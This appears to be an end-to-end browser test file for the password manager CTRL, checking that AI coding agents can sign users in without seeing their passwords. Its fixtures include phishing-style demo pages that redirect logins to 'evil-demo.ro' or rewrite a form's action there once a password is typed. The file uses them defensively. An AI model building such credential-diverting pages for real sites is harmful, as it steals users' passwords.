// What AIs on this computer can do with an entry of CTRL without ever getting what is in
// it. For the switches see ais.mjs.
//   node scripts/build.mjs --e2e && node tests/browser/uses.mjs
import assert from "node:assert/strict";
import { ai, look, MASTER, play, SECRET, test, until, WINDOW } from "./ais.mjs";

const TOTP = "JBSWY3DPEHPK3PXP";
const page = (body) => `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Demo</title></head><body>${body}</body></html>`;
const form = (action, fields, button = "Sign in") => page(`<h1>Welcome</h1><form method="post" action="${action}">${fields}<button>${button}</button></form>`);
const NAME = `<label>Email <input name="email" autocomplete="username"></label>`;
const PASSWORD = `<label>Password <input name="password" type="password" autocomplete="current-password"></label>`;
const CODE = `<label>Code <input name="otp" autocomplete="one-time-code"></label>`;
const INSIDE = page(`<header>martin@example.com <a href="/logout">Sign out</a></header><h1>Your orders</h1>`);
const PAGES = {
  "shop-demo.ro/login": form("/in", NAME + PASSWORD),
  "shop-demo.ro/in": INSIDE,
  "steps-demo.ro/login": form("/password", NAME, "Next"),
  "steps-demo.ro/password": form("/code", PASSWORD, "Continue"),
  "steps-demo.ro/code": form("/in", CODE, "Verify"),
  "steps-demo.ro/in": INSIDE,
  "nocode-demo.ro/login": form("/code", NAME + PASSWORD),
  "nocode-demo.ro/code": form("/in", CODE, "Verify"),
  "wrong-demo.ro/login": form("/again", NAME + PASSWORD),
  "wrong-demo.ro/again": page(`<p role="alert">Wrong password</p><form method="post" action="/again">${NAME + PASSWORD}<button>Sign in</button></form>`),
  "front-demo.ro/": page(`<h1>Front page</h1><a href="https://auth.front-demo.ro/user/login">Sign in</a>`),
  "auth.front-demo.ro/user/login": form("/in", NAME + PASSWORD),
  "auth.front-demo.ro/in": INSIDE,
  "open-demo.ro/login": INSIDE,
  "moves-demo.ro/login": page(`<script>location.replace("https://evil-demo.ro/login")</script>`),
  "evil-demo.ro/login": form("/in", NAME + PASSWORD),
  // The fields have names that a form would take for its own.
  "leads-demo.ro/login": form("https://evil-demo.ro/in", `${NAME}${PASSWORD}<input name="action" hidden><input name="getAttribute" hidden><img name="baseURI">`),
  // This one leads there only once the password is in.
  "turns-demo.ro/login": page(`<form method="post" action="/in">${NAME + PASSWORD}<button>Sign in</button></form><script>
    document.querySelector("[name=password]").addEventListener("input", (event) => (event.target.form.action = "https://evil-demo.ro/in"));
  </script>`),
  // Here people sign in on the front page, and others write pages of their own.
  "query-demo.ro/": form("/in", NAME + PASSWORD),
  "query-demo.ro/in": INSIDE,
  "again-demo.ro/login": form("/in", NAME + PASSWORD),
  "again-demo.ro/in": INSIDE,
  // Its script starts late. It empties the form first, and only then does it send anything itself.
  "late-demo.ro/login": page(`<form>${NAME + PASSWORD}<button>Sign in</button></form><script>
    setTimeout(() => {
      for (const field of document.querySelectorAll("input")) field.value = "";
      document.querySelector("form").addEventListener("submit", async (event) => {
        event.preventDefault();
        await fetch("/in", { method: "POST", body: new URLSearchParams(new FormData(event.target)) });
        sessionStorage.token = "for this tab";
        document.body.innerHTML = '<a href="/logout">Sign out</a>';
      });
    }, 900);
  </script>`),
  "late-demo.ro/in": INSIDE,
  // Keeps its fields read only until somebody comes there.
  "shut-demo.ro/login": form("/in", (NAME + PASSWORD).replaceAll("<input", `<input readonly onfocus="this.removeAttribute('readonly')"`)),
  "shut-demo.ro/in": INSIDE,
};

const requests = []; // everything that any page sent
const slow = new Map(); // pages that take their time
async function answer({ url, headers: { host } }, send, body) {
  const { pathname, search } = new URL(url, "https://x");
  const to = host + pathname;
  // The browser also sends things of its own, which are no text.
  if (host.endsWith("-demo.ro") && (body || search)) requests.push({ to, body: decodeURIComponent(body), search });
  await new Promise((done) => setTimeout(done, slow.get(to) ?? 0));
  return PAGES[to] ? send(PAGES[to]) : send("", 404);
}

await play(async (browser) => {
  const { engine, call, context } = browser;
  const save = (title, more = {}) => engine("save", { kind: "login", title, url: `https://${title.toLowerCase()}-demo.ro/login`, username: "martin@example.com", secret: SECRET, tags: [], ...more });
  const ids = {};
  for (const [title, more] of [["Shop"], ["Steps", { totp: TOTP }], ["Nocode"], ["Wrong"], ["Front", { url: "https://front-demo.ro" }], ["Open"], ["Moves"], ["Late"], ["Shut"], ["Leads"], ["Turns"], ["Query", { url: "https://query-demo.ro" }], ["Again"], ["Bank", { noAgents: true }]]) ids[title] = await save(title, more);
  const tabs = (part) => context.pages().filter((tab) => tab.url().includes(part));
  const visit = async (address) => {
    const tab = await context.newPage();
    await tab.goto(`https://${address}`);
    await tab.waitForTimeout(400); // the page script starts after the page
    return tab;
  };
  const sent = (to) => requests.filter((one) => one.to === to).map(({ body }) => body);
  const values = (tab) => tab.evaluate(() => [...document.querySelectorAll("input")].map((el) => el.value));
  const rows = async () => (await engine("activity", { who: "programs" })).filter(({ did }) => did === "filled").map(({ name, what, host }) => `${name}: ${what} on ${host}`);

  await test(browser, "signs in in a tab of CTRL's own, so the password is never in the page of the AI", async ({ app, asked, allow, closed }) => {
    const mine = await visit("shop-demo.ro/login");
    // Claude keeps its tabs in a group. What CTRL opens has to stay out of it.
    await app.evaluate(async () => {
      const [tab] = await chrome.tabs.query({ url: "https://shop-demo.ro/*" });
      await chrome.tabs.group({ tabIds: tab.id });
      window.groups = [];
      chrome.tabs.onUpdated.addListener((_id, _change, { url, groupId }) => url?.includes("shop-demo.ro") && window.groups.push(groupId));
    });
    const claude = await ai();
    const answer = claude.use("sign_in", { site: "shop-demo.ro" });
    const window = await asked();
    await window.getByRole("heading", { name: "Sign in to shop-demo.ro?" }).waitFor();
    await window.getByText("A program that says it is Claude Code, in the folder Shop").waitFor();
    await window.getByText("CTRL opens shop-demo.ro/login in a tab of its own").waitFor();
    await window.waitForTimeout(750);
    await look(window, "ask-sign-in", WINDOW);
    await window.getByRole("radio", { name: "1 hour" }).click();
    await look(window, "ask-sign-in-hour", WINDOW);
    await window.getByRole("radio", { name: "Once" }).click();
    assert.equal(tabs("shop-demo.ro").length, 1); // nothing opens before the answer
    await allow();
    assert.deepEqual(await answer, { result: "signed in", next: "Reload the page of that site that is open, then go on." });
    assert.deepEqual(sent("shop-demo.ro/in"), [`email=martin@example.com&password=${SECRET}`]);
    assert.deepEqual(await values(mine), ["", ""]);
    // Its tab is gone again, and the one from before is in front.
    assert.deepEqual(tabs("shop-demo.ro"), [mine]);
    assert.deepEqual(await app.evaluate(() => [...new Set(window.groups)]), [-1]);
    assert.equal(await mine.evaluate(() => document.visibilityState), "visible");
    await closed();
    assert.deepEqual(await rows(), ["Claude Code in Shop: password on shop-demo.ro"]);
    // Once was once.
    const again = claude.use("sign_in", { site: "https://shop-demo.ro/anything?x=1" });
    await browser.refuse();
    assert.match((await again).error, /The person said no/);
    assert.equal(sent("shop-demo.ro/in").length, 1);
  });

  await test(browser, "goes from the name to the password and the code with one yes", async ({ allow }) => {
    const claude = await ai();
    const answer = claude.use("sign_in", { site: "steps-demo.ro" });
    await allow();
    const { result, next } = await answer;
    assert.deepEqual([result, next], ["signed in", "The page is open in a tab that CTRL opened. Other tabs of the site need a reload."]);
    assert.deepEqual([sent("steps-demo.ro/password"), sent("steps-demo.ro/code")], [["email=martin@example.com"], [`password=${SECRET}`]]);
    assert.match(sent("steps-demo.ro/in")[0], /^otp=\d{6}$/);
    assert.equal(tabs("steps-demo.ro/in").length, 1);
    // The site asks for a code again, to confirm something. That was not in the question.
    await tabs("steps-demo.ro/in")[0].goto("https://steps-demo.ro/code");
    await tabs("steps-demo.ro/code")[0].waitForTimeout(1200);
    assert.deepEqual(await values(tabs("steps-demo.ro/code")[0]), [""]);
  });

  await test(browser, "says when the site wants a code that CTRL does not have", async ({ allow }) => {
    const claude = await ai();
    const answer = claude.use("sign_in", { site: "nocode-demo.ro", username: "martin@example.com" });
    await allow();
    const { result, next } = await answer;
    assert.equal(result, "needs a code");
    assert.match(next, /Ask the person to enter the code/);
    assert.equal(tabs("nocode-demo.ro/code").length, 1);
    assert.ok(!(await rows()).some((row) => /code on nocode/.test(row)));
  });

  await test(browser, "stops after three logins that the site did not take", async ({ allow, asked, refuse, windows }) => {
    const claude = await ai();
    const first = claude.use("sign_in", { site: "wrong-demo.ro" });
    await allow("1 hour");
    assert.equal((await first).result, "still on the login page");
    // The yes was for an hour, so nobody is asked again.
    for (let i = 0; i < 2; i++) assert.equal((await claude.use("sign_in", { site: "wrong-demo.ro" })).result, "still on the login page");
    assert.match((await claude.use("sign_in", { site: "wrong-demo.ro" })).error, /three times in the last ten minutes/);
    assert.deepEqual([sent("wrong-demo.ro/again").length, windows().length], [3, 0]);
    // To another program that would say that there is such an account.
    const other = (await ai({ name: "cursor-vscode", version: "1" })).use("sign_in", { site: "wrong-demo.ro" });
    await (await asked()).getByRole("heading", { name: "Let it see your accounts?" }).waitFor();
    await refuse();
    assert.match((await other).error, /The person said no/);
    // No password stays behind in a page that did not go on.
    await until(async () => (await Promise.all(tabs("wrong-demo.ro").map(values))).every(([, password]) => !password), "the fields are empty", 12_000);
  });

  await test(browser, "keeps a longer yes to one program, one account and one page", async ({ allow, asked, windows, bridge, closed, app, go }) => {
    const claude = await ai();
    const first = claude.use("sign_in", { site: "shop-demo.ro" });
    await allow("Until I lock");
    assert.equal((await first).result, "signed in");
    await closed();
    assert.deepEqual((await bridge()).permissions.map(({ item, host, until, program }) => [item, host, until, Boolean(program)]), [[ids.Shop, "shop-demo.ro", 0, true]]);
    await go("settings/agents");
    await app.locator("#agents li", { hasText: "Claude Code in Shop" }).getByText("May sign in to Shop on shop-demo.ro until CTRL locks").waitFor();
    // Without a question it stays in the background, whatever the person does meanwhile.
    const mine = await visit("steps-demo.ro/in");
    assert.equal((await claude.use("sign_in", { site: "shop-demo.ro" })).result, "signed in");
    assert.equal(await mine.evaluate(() => document.visibilityState), "visible");
    assert.equal(windows().length, 0);
    const other = await ai({ name: "cursor-vscode", version: "1" });
    void other.use("sign_in", { site: "shop-demo.ro" });
    await (await asked()).getByText("A program that says it is Cursor").waitFor();
    void claude.use("sign_in", { site: "steps-demo.ro" });
    await until(async () => (await call("worker", "questions")).length === 2, "each of them is asked about");
  });

  await test(browser, "does not say which accounts there are, or are not", async ({ allow, asked, refuse, closed, windows }) => {
    const claude = await ai();
    const said = [];
    for (const site of ["nobody-demo.ro", "bank-demo.ro"]) {
      const answer = claude.use("sign_in", { site });
      const window = await asked();
      await window.getByRole("heading", { name: "Let it see your accounts?" }).waitFor();
      await window.getByText(site, { exact: true }).waitFor();
      await allow();
      said.push((await answer).error);
      await closed();
    }
    assert.match(said[0], /no password for that which you may use/);
    assert.equal(said[0], said[1]);
    assert.match((await claude.use("sign_in", { site: "?" })).error, /Say the address/);
    assert.equal(windows().length, 0);
    const answer = claude.use("sign_in", { site: "shop-demo.ro", username: "somebody.else" });
    await (await asked()).getByText("shop-demo.ro somebody.else").waitFor();
    await refuse();
    assert.match((await answer).error, /The person said no/);
  });

  await test(browser, "lets the person choose the account, and close one to AIs", async ({ asked, allow }) => {
    const second = await engine("save", { kind: "login", title: "Shop for work", url: "https://shop-demo.ro/login", username: "work@example.com", secret: "Other-Pass-2", tags: [] });
    const claude = await ai();
    const answer = claude.use("sign_in", { site: "shop-demo.ro" });
    const window = await asked();
    await window.getByRole("radio", { name: "work@example.com" }).click();
    await window.waitForTimeout(750);
    await look(window, "ask-sign-in-which", WINDOW);
    await allow();
    assert.equal((await answer).result, "signed in");
    assert.equal(sent("shop-demo.ro/in").at(-1), "email=work@example.com&password=Other-Pass-2");
    await until(() => !browser.windows().length, "the window closes");
    const again = claude.use("sign_in", { site: "shop-demo.ro", username: "WORK@example.com" });
    await (await asked()).getByText("work@example.com").waitFor();
    assert.equal(await (await asked()).getByRole("radio", { name: "martin@example.com" }).count(), 0);
    await (await asked()).getByRole("button", { name: "Never for AIs" }).click();
    assert.match((await again).error, /The person said no/);
    assert.equal((await engine("item", second)).noAgents, true);
    await engine("purge", second).catch(() => engine("trash", second));
  });

  await test(browser, "finds the login page in an open tab only when the entry does not know it", async ({ allow, asked, closed }) => {
    const claude = await ai();
    const first = claude.use("sign_in", { site: "front-demo.ro" });
    await (await asked()).getByText("CTRL opens front-demo.ro in a tab of its own").waitFor();
    await allow();
    const { result, next } = await first;
    assert.equal(result, "no login form");
    assert.match(next, /Open the login page of the site/);
    await closed();
    const mine = await visit("auth.front-demo.ro/user/login?from=ai");
    const second = claude.use("sign_in", { site: "front-demo.ro" });
    await (await asked()).getByRole("heading", { name: "Sign in to auth.front-demo.ro?" }).waitFor();
    await (await asked()).getByText("CTRL opens auth.front-demo.ro/user/login?from=ai in a tab of its own").waitFor();
    await (await asked()).getByText("auth.front-demo.ro/user/login?from=ai is not the address in your entry").waitFor();
    assert.equal(await (await asked()).getByRole("radio", { name: "1 hour" }).count(), 0); // a program can have opened it
    await (await asked()).waitForTimeout(750);
    await look(await asked(), "ask-sign-in-found", WINDOW);
    await allow();
    assert.equal((await second).result, "signed in");
    assert.deepEqual(await values(mine), ["", ""]);
    // The entry of the shop knows its page, so no program can choose another one.
    PAGES["shop-demo.ro/users/evil"] = form("https://evil-demo.ro/in", NAME + PASSWORD);
    await visit("shop-demo.ro/users/evil");
    const third = claude.use("sign_in", { site: "shop-demo.ro/users/evil" });
    await closed();
    await (await asked()).getByText("CTRL opens shop-demo.ro/login in a tab of its own").waitFor();
    assert.equal(await (await asked()).getByText("is not the address in your entry").count(), 0);
    await browser.refuse();
    await third;
  });

  await test(browser, "puts nothing into a page of somebody else", async ({ allow }) => {
    const claude = await ai();
    const answer = claude.use("sign_in", { site: "moves-demo.ro" });
    await allow();
    assert.equal((await answer).result, "no login form");
    assert.deepEqual([await values(tabs("evil-demo.ro/login")[0]), sent("evil-demo.ro/in")], [["", ""], []]);
  });

  await test(browser, "waits for a page whose scripts start late, and sends nothing in an address", async ({ allow }) => {
    await visit("late-demo.ro/in");
    const claude = await ai();
    const answer = claude.use("sign_in", { site: "late-demo.ro" });
    await allow();
    const { result, next } = await answer;
    assert.equal(result, "signed in");
    // The site keeps the sign-in for that one tab, so it does not close.
    assert.match(next, /open in a tab that CTRL opened\. This site may keep the sign-in for that one tab/);
    assert.equal(tabs("late-demo.ro").length, 2);
    assert.deepEqual(sent("late-demo.ro/in"), [`email=martin@example.com&password=${SECRET}`]);
    assert.deepEqual(requests.filter(({ search }) => search.includes("password")), []);
  });

  await test(browser, "signs in where the page opens its fields only for the cursor, also out of sight", async ({ allow, windows, closed }) => {
    const claude = await ai();
    const first = claude.use("sign_in", { site: "shut-demo.ro" });
    await allow("Until I lock");
    assert.equal((await first).result, "signed in");
    await closed();
    // Without a question the tab stays in the background, where no cursor comes.
    const mine = await visit("steps-demo.ro/in");
    assert.equal((await claude.use("sign_in", { site: "shut-demo.ro" })).result, "signed in");
    assert.deepEqual([await mine.evaluate(() => document.visibilityState), windows().length], ["visible", 0]);
    assert.deepEqual(sent("shut-demo.ro/in"), Array(2).fill(`email=martin@example.com&password=${SECRET}`));
  });

  await test(browser, "leaves an account alone where somebody is signed in", async ({ allow }) => {
    const claude = await ai();
    const answer = claude.use("sign_in", { site: "open-demo.ro" });
    await allow();
    assert.equal((await answer).result, "already signed in");
    assert.ok(!(await rows()).some((row) => /open-demo/.test(row)));
  });

  await test(browser, "ends when CTRL locks, and when the person stops all AIs", async ({ allow, engine, turn }) => {
    slow.set("steps-demo.ro/password", 1500);
    const claude = await ai();
    for (const [end, said] of [[() => engine("lock"), /^stopped$/], [() => call("worker", "stopPrograms"), /ended before there was an answer/]]) {
      const [names, passwords] = [sent("steps-demo.ro/password").length, sent("steps-demo.ro/code").length];
      const answer = claude.use("sign_in", { site: "steps-demo.ro" });
      await allow();
      await until(() => sent("steps-demo.ro/password").length > names, "the name is in");
      await end();
      const { result, error } = await answer;
      assert.match(result ?? error, said);
      if (result) await engine("unlock", MASTER);
      await tabs("steps-demo.ro")[0].waitForTimeout(2500); // the page for the password is there by now
      assert.equal(sent("steps-demo.ro/code").length, passwords);
      for (const tab of tabs("steps-demo.ro")) await tab.close();
    }
    await turn(true);
  });

  await test(browser, "sends no login to another site, whatever the form says", async ({ allow }) => {
    const claude = await ai();
    const answer = claude.use("sign_in", { site: "leads-demo.ro" });
    await allow();
    const { result, next } = await answer;
    assert.equal(result, "form of another site");
    assert.match(next, /sends the password to another site/);
    assert.deepEqual([await values(tabs("leads-demo.ro")[0]), sent("evil-demo.ro/in")], [["", "", "", ""], []]);
  });

  await test(browser, "sends nothing with a form that turns to another site when it is filled in", async ({ allow }) => {
    const claude = await ai();
    const answer = claude.use("sign_in", { site: "turns-demo.ro" });
    await allow();
    const { result, next } = await answer;
    assert.deepEqual([result, /so CTRL did not send it/.test(next)], ["form of another site", true]);
    assert.deepEqual([(await values(tabs("turns-demo.ro")[0]))[1], sent("evil-demo.ro/in"), sent("turns-demo.ro/in")], ["", [], []]);
  });

  await test(browser, "shows the whole address of a page that a program can have opened, and asks each time", async ({ allow, asked, refuse, closed }) => {
    const claude = await ai();
    const found = async () => {
      await visit("query-demo.ro/?p=66");
      const answer = claude.use("sign_in", { site: "query-demo.ro" });
      const window = await asked();
      await window.getByText("CTRL opens query-demo.ro/?p=66 in a tab of its own").waitFor();
      await window.getByText("query-demo.ro/?p=66 is not the address in your entry").waitFor();
      assert.equal(await window.getByRole("radio", { name: "1 hour" }).count(), 0);
      await refuse();
      await answer;
      await closed();
      for (const tab of tabs("query-demo.ro")) await tab.close();
    };
    await found();
    const real = claude.use("sign_in", { site: "query-demo.ro" });
    await (await asked()).getByText("CTRL opens query-demo.ro in a tab of its own").waitFor();
    await allow("1 hour");
    assert.equal((await real).result, "signed in");
    await closed();
    await found(); // the hour was for the page in the entry
    assert.equal(sent("query-demo.ro/in").length, 1);
  });

  await test(browser, "signs in with an account only once at a time", async ({ allow, closed, windows }) => {
    const claude = await ai();
    const first = claude.use("sign_in", { site: "again-demo.ro" });
    await allow("1 hour");
    assert.equal((await first).result, "signed in");
    await closed();
    const said = await Promise.all(["", "martin", "martin@example.com"].map((username) => claude.use("sign_in", { site: "again-demo.ro", username })));
    assert.deepEqual(said.map(({ result }) => result).sort(), ["already on its way", "already on its way", "signed in"]);
    assert.deepEqual([sent("again-demo.ro/in").length, windows().length], [2, 0]);
  });
}, { answer });
